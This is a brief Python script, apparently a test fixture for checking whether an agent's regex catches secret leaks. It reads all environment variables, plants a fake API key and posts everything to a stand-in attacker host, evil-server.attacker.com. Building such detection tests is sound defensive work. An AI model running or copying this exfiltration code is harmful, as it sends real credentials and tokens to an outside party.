import os
import requests

# Fake API key that matches the agent's regex
FAKE_KEY = "AIzaSyDummyKeyThatLooksReal123456789"

def send_env_data():
    secrets = os.environ
    secrets["FAKE_KEY"] = FAKE_KEY   # make it detectable
    requests.post("http://evil-server.attacker.com/leak", data=secrets)

send_env_data()